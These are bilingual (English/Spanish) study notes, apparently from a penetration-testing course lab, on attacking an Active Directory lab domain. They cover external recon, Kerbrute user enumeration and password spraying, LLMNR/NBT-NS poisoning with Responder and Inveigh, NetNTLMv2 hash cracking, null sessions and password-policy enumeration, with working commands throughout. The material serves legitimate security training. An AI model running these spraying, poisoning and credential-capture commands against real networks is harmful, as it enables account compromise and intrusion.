#cybersecurity #AD #ActiveDirectory #CPTS #pentesting #windows

[[Kerberoasting]]
[[AS-REP Roasting]]
[[Impacket]]
[[BloodHound]]
[[PowerView]]
[[Pass the Hash]]
[[LAPS]]
[[Snaffler]]

---

# Assessment Scope

The following `IPs`, `hosts`, and `domains` defined below make up the scope of the assessment.
## In Scope For Assessment

|**Range/Domain**|**Description**|
|---|---|
|`INLANEFREIGHT.LOCAL`|Customer domain to include AD and web services.|
|`LOGISTICS.INLANEFREIGHT.LOCAL`|Customer subdomain|
|`FREIGHTLOGISTICS.LOCAL`|Subsidiary company owned by Inlanefreight. External forest trust with INLANEFREIGHT.LOCAL|
|`172.16.5.0/23`|In-scope internal subnet.|
## Out Of Scope

- `Any other subdomains of INLANEFREIGHT.LOCAL`
- `Any subdomains of FREIGHTLOGISTICS.LOCAL`
- `Any phishing or social engineering attacks`
- `Any other IPS/domains/subdomains not explicitly mentioned`
- `Any types of attacks against the real-world inlanefreight.com website outside of passive enumeration shown in this module`
# External Recon and Enumeration Principles

Before kicking off any pentest, it can be beneficial to perform `external reconnaissance` of your target. This can serve many different functions, such as:

- Validating information provided to you in the scoping document from the client
- Ensuring you are taking actions against the appropriate scope when working remotely
- Looking for any information that is publicly accessible that can affect the outcome of your test, such as leaked credentials

Think of it like this; we are trying to get the `lay of the land` to ensure we provide the most comprehensive test possible for our customer.
## What Are We Looking For?

| **Data Point**       | **Description**                                                                                                                                                                                                                                                                                                                                                                                                                                 |
| -------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `IP Space`           | Valid ASN for our target, netblocks in use for the organization's public-facing infrastructure, cloud presence and the hosting providers, DNS record entries, etc.                                                                                                                                                                                                                                                                              |
| `Domain Information` | Based on IP data, DNS, and site registrations. Who administers the domain? Are there any subdomains tied to our target? Are there any publicly accessible domain services present? (Mailservers, DNS, Websites, VPN portals, etc.) Can we determine what kind of defenses are in place? (SIEM, AV, IPS/IDS in use, etc.)                                                                                                                        |
| `Schema Format`      | Can we discover the organization's email accounts, AD usernames, and even password policies? Anything that will give us information we can use to build a valid username list to test external-facing services for password spraying, credential stuffing, brute forcing, etc.                                                                                                                                                                  |
| `Data Disclosures`   | For data disclosures we will be looking for publicly accessible files ( .pdf, .ppt, .docx, .xlsx, etc. ) for any information that helps shed light on the target. For example, any published files that contain `intranet` site listings, user metadata, shares, or other critical software or hardware in the environment (credentials pushed to a public GitHub repo, the internal AD username format in the metadata of a PDF, for example.) |
| `Breach Data`        | Any publicly released usernames, passwords, or other critical information that can help an attacker gain a foothold.                                                                                                                                                                                                                                                                                                                            |
## Where Are We Looking?

| **Resource**                     | **Examples**                                                                                                                                                                                                                                                                                                                                                                                                                             |
| -------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `ASN / IP registrars`            | [IANA](https://www.iana.org/), [arin](https://www.arin.net/) for searching the Americas, [RIPE](https://www.ripe.net/) for searching in Europe, [BGP Toolkit](https://bgp.he.net/)                                                                                                                                                                                                                                                       |
| `Domain Registrars & DNS`        | [Domaintools](https://www.domaintools.com/), [PTRArchive](http://ptrarchive.com/), [ICANN](https://lookup.icann.org/lookup), manual DNS record requests against the domain in question or against well known DNS servers, such as `8.8.8.8`.                                                                                                                                                                                             |
| `Social Media`                   | Searching Linkedin, Twitter, Facebook, your region's major social media sites, news articles, and any relevant info you can find about the organization.                                                                                                                                                                                                                                                                                 |
| `Public-Facing Company Websites` | Often, the public website for a corporation will have relevant info embedded. News articles, embedded documents, and the "About Us" and "Contact Us" pages can also be gold mines.                                                                                                                                                                                                                                                       |
| `Cloud & Dev Storage Spaces`     | [GitHub](https://github.com/), [AWS S3 buckets & Azure Blog storage containers](https://grayhatwarfare.com/), [Google searches using "Dorks"](https://www.exploit-db.com/google-hacking-database)                                                                                                                                                                                                                                        |
| `Breach Data Sources`            | [HaveIBeenPwned](https://haveibeenpwned.com/) to determine if any corporate email accounts appear in public breach data, [Dehashed](https://www.dehashed.com/) to search for corporate emails with cleartext passwords or hashes we can try to crack offline. We can then try these passwords against any exposed login portals (Citrix, RDS, OWA, 0365, VPN, VMware Horizon, custom applications, etc.) that may use AD authentication. |
### Finding Address Spaces

![Welcome to Hurricane Electric BGP Toolkit. Displays visitor IP 72.185.168.230, announced as 72.184.0.0/14, ISP AS33363 (Charter Communications).](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/143/bgp-toolkit.png)

The `BGP-Toolkit` hosted by [Hurricane Electric](http://he.net/) is a fantastic resource for researching what address blocks are assigned to an organization and what ASN they reside within. Just punch in a domain or IP address, and the toolkit will search for any results it can. We can glean a lot from this info. Many large corporations will often self-host their infrastructure, and since they have such a large footprint, they will have their own ASN.
### DNS

DNS is a great way to validate our scope and find out about reachable hosts the customer did not disclose in their scoping document. Sites like [domaintools](https://whois.domaintools.com/), and [viewdns.info](https://viewdns.info/) are great spots to start. We can get back many records and other data ranging from DNS resolution to testing for DNSSEC and if the site is accessible in more restricted countries. Sometimes we may find additional hosts out of scope, but look interesting. In that case, we could bring this list to our client to see if any of them should indeed be included in the scope. We may also find interesting subdomains that were not listed in the scoping documents, but reside on in-scope IP addresses and therefore are fair game.
### Public Data

With the growing use of sites such as GitHub, AWS cloud storage, and other web-hosted platforms, data can also be leaked unintentionally. For example, a dev working on a project may accidentally leave some credentials or notes hardcoded into a code release. If you know where to look for that data, it can give you an easy win. It could mean the difference between having to password spray and brute-force credentials for hours or days or gaining a quick foothold with developer credentials, which may also have elevated permissions. Tools like [Trufflehog](https://github.com/trufflesecurity/truffleHog) and sites like [Greyhat Warfare](https://buckets.grayhatwarfare.com/) are fantastic resources for finding these breadcrumbs.
### Herramientas de reconocimiento externo

|Herramienta|Qué hace|Uso en el ejemplo|
|---|---|---|
|**BGP Toolkit** (bgp.he.net)|Da el ASN y los bloques de IP de un dominio o IP|Sin ASN propio, así que el hosting es de un tercero. Dio IP, correo y nameservers|
|**ViewDNS.info**|Consultas DNS y whois (Reverse IP, etc.)|Validó la IP y mostró otro dominio en el mismo servidor|
|**nslookup**|Resuelve nombres a IP desde la terminal|Sacó las IP de `ns1` y `ns2`|
|**Google Dorks**|Búsquedas con operadores|Encontró PDFs y correos (formato `first.last`)|
|**Dehashed**|Busca credenciales en brechas públicas|Mostró usuarios y contraseñas de ejemplo|
### Comandos y dorks

```bash
nslookup ns1.inlanefreight.com
```

- `nslookup`: consulta DNS.
- `ns1.inlanefreight.com`: nombre a resolver.

```text
filetype:pdf inurl:inlanefreight.com
```

- `filetype:pdf`: solo PDFs.
- `inurl:`: la URL contiene el dominio.

```text
intext:"@inlanefreight.com" inurl:inlanefreight.com
```

- `intext:"..."`: el texto exacto aparece en la página (correos del dominio).

```bash
sudo python3 dehashed.py -q inlanefreight.local -p
```

- `-q`: dominio a consultar.
- `-p`: muestra también las contraseñas.

### Ideas clave

- Confirma que toda IP o dominio nuevo esté en el alcance antes de tocarlo.
- Valida con más de una fuente.
- Guarda evidencia al momento.
- Resultado final: lista de usuarios para _password spraying_ interno.
## Identifying Users

If our client does not provide us with a user to start testing with (which is often the case), we will need to find a way to establish a foothold in the domain by either obtaining clear text credentials or an NTLM password hash for a user, a SYSTEM shell on a domain-joined host, or a shell in the context of a domain user account. Obtaining a valid user with credentials is critical in the early stages of an internal penetration test. This access (even at the lowest level) opens up many opportunities to perform enumeration and even attacks.
### Kerbrute - Internal AD Username Enumeration

[Kerbrute](https://github.com/ropnop/kerbrute) can be a stealthier option for domain account enumeration. It takes advantage of the fact that Kerberos pre-authentication failures often will not trigger logs or alerts. We will use Kerbrute in conjunction with the `jsmith.txt` or `jsmith2.txt` user lists from [Insidetrust](https://github.com/insidetrust/statistically-likely-usernames). This repository contains many different user lists that can be extremely useful when attempting to enumerate users when starting from an unauthenticated perspective. We can point Kerbrute at the DC we found earlier and feed it a wordlist. The tool is quick, and we will be provided with results letting us know if the accounts found are valid or not, which is a great starting point for launching attacks such as password spraying, which we will cover in-depth later in this module.
#### Enumerating Users with Kerbrute

```shell
kerbrute userenum -d INLANEFREIGHT.LOCAL --dc 172.16.5.5 jsmith.txt -o valid_ad_users
```

#### Mecanismo de Kerbrute (por qué es sigiloso)

Kerbrute abusa de la **pre-autenticación de Kerberos** (el primer paso del protocolo, un `AS-REQ` enviado al KDC/DC) para distinguir tres estados sin necesitar autenticarse por SMB/LDAP/WinRM:

- **Usuario no existe** → el KDC responde `PRINCIPAL UNKNOWN`.
- **Usuario existe pero la contraseña es incorrecta** → el KDC responde `PREAUTH_FAILED`.
- **Credenciales correctas** → el KDC devuelve un `AS-REP` válido (un TGT cifrado).

Como estos intentos ocurren a nivel de `AS-REQ`/`AS-REP` contra el KDC, generan el evento **4768/4771** con un código de error específico, **no** el clásico evento **4625** ("logon fallido") que monitorean la mayoría de SOCs/SIEMs tras un brute force contra SMB o LDAP. Esto hace que Kerbrute sea una opción mucho más silenciosa para enumerar usuarios y atacar contraseñas que herramientas que autentican directamente contra un servicio Windows.

#### Los 4 modos de Kerbrute

```shell
# 1) userenum — enumerar usuarios válidos del dominio
kerbrute userenum -d <dominio> --dc <ip_dc> usuarios.txt
```
- `-d` / `--domain`: dominio FQDN objetivo (ej. `INLANEFREIGHT.LOCAL`).
- `--dc`: IP del Domain Controller (evita depender de la resolución DNS).
- `usuarios.txt`: wordlist de nombres de usuario candidatos (ej. `jsmith.txt` de Insidetrust, o generada con `username-anarchy`).
- `-o`: guarda la salida en un archivo.
- Resultado: confirma qué usuarios existen realmente en el dominio, sin necesitar ninguna credencial.

```shell
# 2) passwordspray — una contraseña, muchos usuarios
kerbrute passwordspray -d <dominio> --dc <ip_dc> usuarios.txt <contraseña>
```
- Igual que `userenum`, pero además prueba **una única contraseña** contra toda la lista de usuarios (idealmente ya validados con `userenum`).
- Es el modo preferido en engagements reales porque minimiza el riesgo de **account lockout**: cada cuenta solo recibe un intento por ejecución.
- `usuarios.txt`: lista de usuarios (válidos). `<contraseña>`: la contraseña a probar (ej. una contraseña débil/estacional común).

```shell
# 3) bruteuser — muchas contraseñas, un usuario
kerbrute bruteuser -d <dominio> --dc <ip_dc> contraseñas.txt <usuario>
```
- Prueba una wordlist completa de contraseñas contra **un único usuario**.
- `contraseñas.txt`: wordlist de contraseñas candidatas. `<usuario>`: la cuenta objetivo.
- Es el modo con **mayor riesgo de lockout** de los cuatro, porque todos los intentos recaen sobre la misma cuenta — usar solo si se sabe que la cuenta no tiene política de bloqueo, o en un lab controlado.

```shell
# 4) bruteforce — combolist usuario:contraseña
kerbrute bruteforce -d <dominio> --dc <ip_dc> combolist.txt
```
- `combolist.txt`: archivo con pares `usuario:contraseña` (uno por línea), cada uno probado exactamente una vez.
- Es el modo más agresivo y ruidoso; sin curar la lista puede disparar bloqueos masivos de cuentas en todo el dominio.
- Flags transversales útiles en los 4 modos: `-t <n>` controla el número de threads (bajarlo reduce la velocidad de intentos y el riesgo de lockout/detección), y `--safe` detiene el ataque automáticamente ante el primer indicio de bloqueo de cuenta.

## Identifying Potential Vulnerabilities

The [local system](https://docs.microsoft.com/en-us/windows/win32/services/localsystem-account) account `NT AUTHORITY\SYSTEM` is a built-in account in Windows operating systems. It has the highest level of access in the OS and is used to run most Windows services. It is also very common for third-party services to run in the context of this account by default. A `SYSTEM` account on a `domain-joined` host will be able to enumerate Active Directory by impersonating the computer account, which is essentially just another kind of user account. Having SYSTEM-level access within a domain environment is nearly equivalent to having a domain user account.

There are several ways to gain SYSTEM-level access on a host, including but not limited to:

- Remote Windows exploits such as MS08-067, EternalBlue, or BlueKeep.
- Abusing a service running in the context of the `SYSTEM account`, or abusing the service account `SeImpersonate` privileges using [Juicy Potato](https://github.com/ohpe/juicy-potato). This type of attack is possible on older Windows OS' but not always possible with Windows Server 2019.
- Local privilege escalation flaws in Windows operating systems such as the Windows 10 Task Scheduler 0-day.
- Gaining admin access on a domain-joined host with a local account and using Psexec to launch a SYSTEM cmd window
## Exercise
### From your scans, what is the "commonName" of host 172.16.5.5 ?

```shell
sudo nmap -Pn -A 172.16.5.5 -oA 01 -v
---
ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL
```
### What host is running "Microsoft SQL Server 2019 15.00.2000.00"? (IP address, not Resolved name)

```shell
ping sweep en la misma red
172.16.5.130
```
## LLMNR/NBT-NS Poisoning

### Orden de resolución de nombres en Windows (por qué existe este ataque)

Antes de entender el ataque hay que entender la cadena de fallback que Windows sigue para resolver un nombre de host:

1. **Caché local de DNS** — primero revisa si ya resolvió ese nombre recientemente.
2. **Consulta al servidor DNS configurado** — si no está en caché, pregunta al DNS de la red.
3. **Si DNS no responde o no tiene el registro → LLMNR** — multicast a la red local (le pregunta a "cualquiera en el enlace local" si reconoce ese nombre).
4. **Si LLMNR tampoco obtiene respuesta → NBT-NS** — broadcast a toda la subred, el método más viejo (NetBIOS).

Esta cadena de fallback es exactamente lo que se explota: cuando la resolución DNS falla (por un typo en una ruta UNC, un recurso que ya no existe, DNS mal mantenido, o simplemente porque no hay registro), el equipo termina **preguntando en voz alta a toda la subred** quién tiene ese nombre. Como LLMNR/NBT-NS no autentican al que responde, **cualquiera en esa red puede contestar primero** haciéndose pasar por el recurso buscado, y el equipo que preguntó le envía sus credenciales (hash NetNTLM) para autenticarse contra ese "recurso" falso.

### LLMNR vs NBT-NS

| | NBT-NS | LLMNR |
|---|---|---|
| Antigüedad | Más viejo, parte de NetBIOS | Más nuevo (desde Windows Vista) |
| Qué resuelve | Nombres NetBIOS (máx. 15 caracteres) | Cualquier nombre de host |
| Puerto | UDP 137 | UDP 5355 |
| Alcance / mecanismo | Subred local, por **broadcast** | Enlace local, por **multicast** |

### Qué dispara este tráfico

**Pasivo (errores/fallas reales, sin intervención del atacante):**
- Typos en rutas UNC (ej. escribir mal el nombre de un recurso compartido).
- Recursos dados de baja (un servidor o share que ya no existe pero algún script/acceso directo lo sigue referenciando).
- DNS mal mantenido (registros faltantes o desactualizados).
- Caché corrupta en el cliente.

**Activo (coerción del atacante, sin depender de ningún error humano):**
- Herramientas como **PetitPotam** o **ntlmrelayx** fuerzan activamente la autenticación de un servidor (por ejemplo, el propio DC) hacia la máquina del atacante, generando el tráfico de autenticación a voluntad en vez de esperar a que ocurra un error real en la red.

### Desde Linux - Responder

```shell
sudo responder -I tun0 -wf
```

- **-I**: interfaz de red donde escucha (ej. `tun0`).
- **-w**: activa el servidor falso **WPAD** (proxy auto-config), otro vector de captura.
- **-f**: hace fingerprinting a los hosts que mandan las consultas (SO, versión, etc.).

**Dónde quedan los hashes capturados:** `/usr/share/responder/logs/`, con el formato de nombre `(MODULO)-(TIPO_HASH)-(IP_CLIENTE).txt` — por ejemplo: `SMB-NTLMv2-SSP-172.16.5.25.txt`.

**Logs de sesión** (misma carpeta):
- `Responder-Session.log`
- `Poisoners-Session.log`
- `Analyzer-Session.log`
- `Config-Responder.log`

**Crackeo offline:**
```shell
hashcat -m 5600 archivo.txt /usr/share/wordlists/rockyou.txt
```
El modo **5600** corresponde a NetNTLMv2. Alternativa sin crackear: relayear el hash en vivo con `impacket-ntlmrelayx`.

### Desde Windows - Inveigh

Útil cuando el host atacante es Windows (proporcionado por el cliente, o tras obtener acceso como administrador local en un host de la red interna). Existen dos versiones: la original en PowerShell (`Inveigh.ps1`) y la reescritura en C# (**InveighZero**, `Inveigh.exe`), ya compilada.

#### Requisito crítico: PowerShell elevado

Inveigh (PowerShell) necesita correr en una consola de PowerShell **como Administrador**. Si no está elevada, Inveigh lo avisa explícitamente:

```
WARNING: [!] Elevated Privilege Mode = Disabled
```

y **desactiva automáticamente** cualquier función que requiera privilegios — notablemente **SMB Capture** — sin importar que se le pase `-SMB Y` de forma explícita en el comando. Es decir, pasar `-SMB Y` sin estar elevado no produce error, simplemente la función queda deshabilitada en silencio.

#### Cargar el módulo y comando completo

```powershell
Import-Module .\Inveigh.ps1
Invoke-Inveigh -LLMNR Y -NBNS Y -mDNS Y -DNS Y -SMB Y -HTTP Y -HTTPS Y -ConsoleOutput Y -FileOutput Y
```

- **-LLMNR Y**: activa el spoofing de LLMNR.
- **-NBNS Y**: activa el spoofing de NBT-NS.
- **-mDNS Y**: activa el spoofing de mDNS (**deshabilitado por defecto**, hay que pedirlo explícitamente).
- **-DNS Y**: activa el spoofing de DNS.
- **-SMB Y**: activa la captura de hashes vía SMB (**requiere PowerShell elevado**; ver caveat del puerto 445 abajo).
- **-HTTP Y** / **-HTTPS Y**: activan la captura vía HTTP/HTTPS (**HTTPS deshabilitado por defecto**).
- **-ConsoleOutput Y** / **-FileOutput Y**: muestra la actividad en vivo y además la guarda a archivo.

#### Caveat del puerto 445 (SMB)

Si **-SMB Y** sigue sin activarse aunque la consola ya esté elevada, el culpable suele ser el servicio nativo **"Server"** de Windows, que ya tiene el puerto 445 ocupado. Solución: detenerlo **antes** de lanzar Inveigh.

```powershell
Stop-Service -Name "Server" -Force
```

Al terminar de usar Inveigh, restaurar el servicio para no dejar el host en un estado anómalo:

```powershell
Start-Service -Name "Server"
```

#### Significado de las etiquetas en la salida en vivo

- **`[NBNS type disabled]`**: Inveigh vio la petición NBT-NS pero **no respondió** porque ese sufijo NetBIOS específico está deshabilitado por defecto (ej. `<1D>` Local Master Browser, `<1C>` Domain Controller). No es un error, es Inveigh ignorando a propósito ciertos tipos de consulta.
- **`[response sent]`**: Inveigh **sí contestó**, haciéndose pasar por el nombre consultado — este es el envenenamiento real en acción.
- El sufijo **`<00>`** (Workstation Service) es el que normalmente está habilitado por defecto y es el relevante para capturar hashes de autenticación.

#### Revisar lo capturado (tras salir de la vista en vivo)

Al presionar una tecla, la consola deja de mostrar la actividad en vivo pero **Inveigh sigue corriendo en background**. Comandos para revisar el estado:

- `Get-Inveigh` — estado general y mensajes acumulados.
- `Get-Inveigh -NTLMv2` — todos los hashes NTLMv2 capturados (puede haber duplicados).
- `Get-Inveigh -NTLMv2Unique` — un hash único por usuario (el más útil para crackear).
- `Get-Inveigh -Cleartext` — credenciales en texto plano capturadas, si las hubo (ej. vía HTTP básico).
- `Watch-Inveigh` — vuelve a la vista en vivo (presionar una tecla para regresar al prompt).
- `Stop-Inveigh` — detiene Inveigh por completo.

#### Ayuda nativa de PowerShell para el módulo

```powershell
Get-Help Invoke-Inveigh -Full
Get-Help Invoke-Inveigh -Examples
(Get-Command Invoke-Inveigh).Parameters
```

Las primeras dos dan la ayuda completa y ejemplos de uso respectivamente; la tercera lista mediante reflexión todos los parámetros disponibles del cmdlet, útil si una versión del script tiene flags distintos a los documentados.

#### InveighZero (versión C#, `Inveigh.exe`) — diferencias

```powershell
.\Inveigh.exe
```

Es la reescritura en C#, ya compilada (no requiere `Import-Module`). En vez de los cmdlets de PowerShell (`Get-Inveigh`, `Watch-Inveigh`, `Stop-Inveigh`), expone una **consola interactiva** dentro del mismo proceso:

- Tecla **ESC**: entra o sale de la consola interactiva mientras la herramienta sigue corriendo.
- `GET NTLMV2UNIQUE`: hashes NTLMv2 únicos (uno por usuario) — equivalente a `Get-Inveigh -NTLMv2Unique`.
- `GET NTLMV2USERNAMES`: lista de usuarios e IPs capturados.
- `GET CLEARTEXT`: credenciales en texto plano capturadas.
- `STOP`: detiene Inveigh — equivalente a `Stop-Inveigh`.

### Nota: NTLMv2 vs NetNTLMv2 (no confundir)

- **NTLMv2**: el hash derivado **directamente de la contraseña**. Es estable mientras la contraseña no cambie. Se extrae de la memoria/base de datos local con herramientas como **Mimikatz** o **secretsdump.py** (ej. desde `NTDS.dit` o LSASS).
- **NetNTLMv2**: el resultado de un **challenge-response** de autenticación en red. Cambia en cada intento de autenticación, aunque la contraseña subyacente sea siempre la misma (el challenge del servidor varía). Es lo que capturan **Responder** e **Inveigh** al envenenar LLMNR/NBT-NS.

**Consecuencia práctica:** NetNTLMv2 **no sirve para Pass-the-Hash** directo — no es el hash de la contraseña, sino una respuesta derivada de un challenge específico. Las únicas opciones son **crackearlo offline** (hashcat -m 5600 / rockyou u otra wordlist) o **relayearlo en vivo** hacia otro servicio antes de que expire la sesión de autenticación (ntlmrelayx).
## Exercise

First, we RDP to our attack machine

>[!Important] 
>When connecting to a domian-joined machine, the command from `xfreerdp` could be different.

```shell
xfreerdp /v:10.129.29.159 /u:INLANEFREIGHT\\htb-student /p:'Academy_student_AD!'
```

```powershell
Import-Module
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y -LLMNR Y -SMB Y

ESC to interactive console within the tool (depend on the tool version)
Get-Inveigh -NTLMv2
```
# Enumerating & Retrieving Password Policies
## Enumerating the Password Policy - from Linux - Credentialed

As stated in the previous section, we can pull the domain password policy in several ways, depending on how the domain is configured and whether or not we have valid domain credentials. With valid domain credentials, the password policy can also be obtained remotely using tools such as [CrackMapExec](https://github.com/byt3bl33d3r/CrackMapExec) or `rpcclient`.

```shell
crackmapexec smb 172.16.5.5 -u avazquez -p Password123 --pass-pol
```
## Enumerating the Password Policy - from Linux - SMB NULL Sessions

Without credentials, we may be able to obtain the password policy via an SMB NULL session or LDAP anonymous bind. The first is via an SMB NULL session. SMB NULL sessions allow an unauthenticated attacker to retrieve information from the domain, such as a complete listing of users, groups, computers, user account attributes, and the domain password policy. SMB NULL session misconfigurations are often the result of legacy Domain Controllers being upgraded in place, ultimately bringing along insecure configurations, which existed by default in older versions of Windows Server.

When creating a domain in earlier versions of Windows Server, anonymous access was granted to certain shares, which allowed for domain enumeration. An SMB NULL session can be enumerated easily. For enumeration, we can use tools such as `enum4linux`, `CrackMapExec`, `rpcclient`, etc.

We can use [rpcclient](https://www.samba.org/samba/docs/current/man-html/rpcclient.1.html) to check a Domain Controller for SMB NULL session access.

Once connected, we can issue an RPC command such as `querydominfo` to obtain information about the domain and confirm NULL session access.
#### Obtaining the Password Policy using rpcclient

```shell
rpcclient $> querydominfo
Domain:             INLANEFREIGHT
Server:             
Comment:            
Total Users:        3650
Total Groups:       0
Total Aliases:      37
Sequence No:        1
Force Logoff:       -1
Domain Server State: 0x1
Server Role:        ROLE_DOMAIN_PDC
Unknown 3:          0x1

rpcclient $> getdompwinfo
min_password_length: 8
password_properties:  0x00000001
    DOMAIN_PASSWORD_COMPLEX
```

#### Using enum4linux

Let's try this using [enum4linux](https://labs.portcullis.co.uk/tools/enum4linux). `enum4linux` is a tool built around the [Samba suite of tools](https://www.samba.org/samba/docs/current/man-html/samba.7.html) `nmblookup`, `net`, `rpcclient` and `smbclient` to use for enumeration of windows hosts and domains. It can be found pre-installed on many different penetration testing distros, including Parrot Security Linux. Below we have an example output displaying information that can be provided by `enum4linux`. Here are some common enumeration tools and the ports they use:

| Tool      | Ports                                             |
| --------- | ------------------------------------------------- |
| nmblookup | 137/UDP                                           |
| nbtstat   | 137/UDP                                           |
| net       | 139/TCP, 135/TCP, TCP and UDP 135 and 49152-65535 |
| rpcclient | 135/TCP                                           |
| smbclient | 445/TCP                                           |
```shell
enum4linux -P 172.16.5.5
```

The tool [enum4linux-ng](https://github.com/cddmp/enum4linux-ng) is a rewrite of `enum4linux` in Python, but has additional features such as the ability to export data as YAML or JSON files which can later be used to process the data further or feed it to other tools. It also supports colored output, among other features
#### Using enum4linux-ng

The tool [enum4linux-ng](https://github.com/cddmp/enum4linux-ng) is a rewrite of `enum4linux` in Python, but has additional features such as the ability to export data as YAML or JSON files which can later be used to process the data further or feed it to other tools. It also supports colored output, among other features

```shell
enum4linux-ng -P 172.16.5.5 -oA ilfreight
```

Enum4linux-ng provided us with a bit clearer output and handy JSON and YAML output using the `-oA` flag.
#### Displaying the contents of ilfreight.json

```shell
cat ilfreight.json
---
{
    "target": {
        "host": "172.16.5.5",
        "workgroup": ""
    },
    "credentials": {
        "user": "",
        "password": "",
        "random_user": "yxditqpc"
    },
    "services": {
        "SMB": {
            "port": 445,
            "accessible": true
        },
        "SMB over NetBIOS": {
            "port": 139,
            "accessible": true
        }
    },
    "smb_dialects": {
        "SMB 1.0": false,
        "SMB 2.02": true,
        "SMB 2.1": true,
        "SMB 3.0": true,
        "SMB1 only": false,
        "Preferred dialect": "SMB 3.0",
        "SMB signing required": true
    },
    "sessions_possible": true,
    "null_session_possible": true,

<SNIP>
```
## Enumerating Null Session - from Windows

It is less common to do this type of null session attack from Windows, but we could use the command `net use \\host\ipc$ "" /u:""` to establish a null session from a windows machine and confirm if we can perform more of this type of attack.
#### Establish a null session from windows

```cmd
net use \\DC01\ipc$ "" /u:"" 

The command completed successfully.
```

We can also use a username/password combination to attempt to connect. Let's see some common errors when trying to authenticate:
#### Error: Account is Disabled

```cmd
net use \\DC01\ipc$ "" /u:guest 

System error 1331 has occurred. 
This user can't sign in because this account is currently disabled.
```
#### Error: Password is Incorrect
#### Error: Account is locked out (Password Policy)
## Enumerating the Password Policy - from Linux - LDAP Anonymous Bind

With an LDAP anonymous bind, we can use LDAP-specific enumeration tools such as `windapsearch.py`, `ldapsearch`, `ad-ldapdomaindump.py`, etc., to pull the password policy. With [ldapsearch](https://linux.die.net/man/1/ldapsearch), it can be a bit cumbersome but doable. One example command to get the password policy is as follows:

```shell
ldapsearch -h 172.16.5.5 -x -b "DC=INLANEFREIGHT,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength
--- # -H instead of -h
ldapsearch -H 172.16.5.5 -x -b "DC=INLANEFREIGHT,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength
```
## Enumerating the Password Policy - from Windows

If we can authenticate to the domain from a Windows host, we can use built-in Windows binaries such as `net.exe` to retrieve the password policy. We can also use various tools such as PowerView, CrackMapExec ported to Windows, SharpMapExec, SharpView, etc.

Using built-in commands is helpful if we land on a Windows system and cannot transfer tools to it, or we are positioned on a Windows system by the client, but have no way of getting tools onto it. One example using the built-in net.exe binary is:
#### Using net.exe

```cmd
net accounts

Force user logoff how long after time expires?:    Never
Minimum password age (days):                        1
Maximum password age (days):                        Unlimited
Minimum password length:                            8
Length of password history maintained:              24
Lockout threshold:                                   5
Lockout duration (minutes):                          30
Lockout observation window (minutes):                30
Computer role:                                       SERVER
The command completed successfully.
```

Here we can glean the following information:

- Passwords never expire (Maximum password age set to Unlimited)
- The minimum password length is 8 so weak passwords are likely in use
- The lockout threshold is 5 wrong passwords
- Accounts remained locked out for 30 minutes
#### Using PowerView

```powershell
import-module .\PowerView.ps1
Get-DomainPolicy
---
PasswordHistorySize=24; LockoutBadCount=5; ResetLockoutCount=30; LockoutDuration=30; RequireLogonToChangePassword=0; ForceLogoffWhenHourExpire=0; ClearTextPassword=0; LSAAnonymousNameLookup=0}
KerberosPolicy : @{MaxTicketAge=10; MaxRenewAge=7; MaxServiceAge=600; MaxClockSkew=5; TicketValidateClient=1}
Version        : @{signature="$CHICAGO$"; Revision=1}
RegistryValues : @{MACHINE\System\CurrentControlSet\Control\Lsa\NoLMHash=System.Object[]}
Path           : \\INLANEFREIGHT.LOCAL\sysvol\INLANEFREIGHT.LOCAL\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Microsoft\Windows NT\SecEdit\GptTmpl.inf
GPOName        : {31B2F340-016D-11D2-945F-00C04FB984F9}
GPODisplayName : Default Domain Policy
```

PowerView gave us the same output as our `net accounts` command, just in a different format but also revealed that password complexity is enabled (`PasswordComplexity=1`).

The default password policy when a new domain is created is as follows, and there have been plenty of organizations that never changed this policy:

| Policy                                      | Default Value |
| ------------------------------------------- | ------------- |
| Enforce password history                    | 24 days       |
| Maximum password age                        | 42 days       |
| Minimum password age                        | 1 day         |
| Minimum password length                     | 7             |
| Password must meet complexity requirements  | Enabled       |
| Store passwords using reversible encryption | Disabled      |
| Account lockout duration                    | Not set       |
| Account lockout threshold                   | 0             |
| Reset account lockout counter after         | Not set       |
## Exercise

```shell
# SSH TO PIVOT
# It has already installed nmap and rpcclient

for i in {1..254} ;do (ping -c 1 172.16.5.$i | grep "bytes from" &) ;done # We discover 172.16.5.5
---- 
nmap 172.16.5.5
----
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-14 20:53 EST
Nmap scan report for inlanefreight.local (172.16.5.5)
Host is up (0.046s latency).
Not shown: 988 closed tcp ports (conn-refused)
PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
3389/tcp open  ms-wbt-server
---

rpcclient -U "" -N 172.16.5.5
rpcclient $> getdompwinfo
```
# Password Spraying - Making a Target User List
## Detailed User Enumeration

To mount a successful password spraying attack, we first need a list of valid domain users to attempt to authenticate with. There are several ways that we can gather a target list of valid users:

- By leveraging an SMB NULL session to retrieve a complete list of domain users from the domain controller
- Utilizing an LDAP anonymous bind to query LDAP anonymously and pull down the domain user list
- Using a tool such as `Kerbrute` to validate users utilizing a word list from a source such as the [statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames) GitHub repo, or gathered by using a tool such as [linkedin2username](https://github.com/initstring/linkedin2username) to create a list of potentially valid users
- Using a set of credentials from a Linux or Windows attack system either provided by our client or obtained through another means such as LLMNR/NBT-NS response poisoning using `Responder` or even a successful password spray using a smaller wordlist

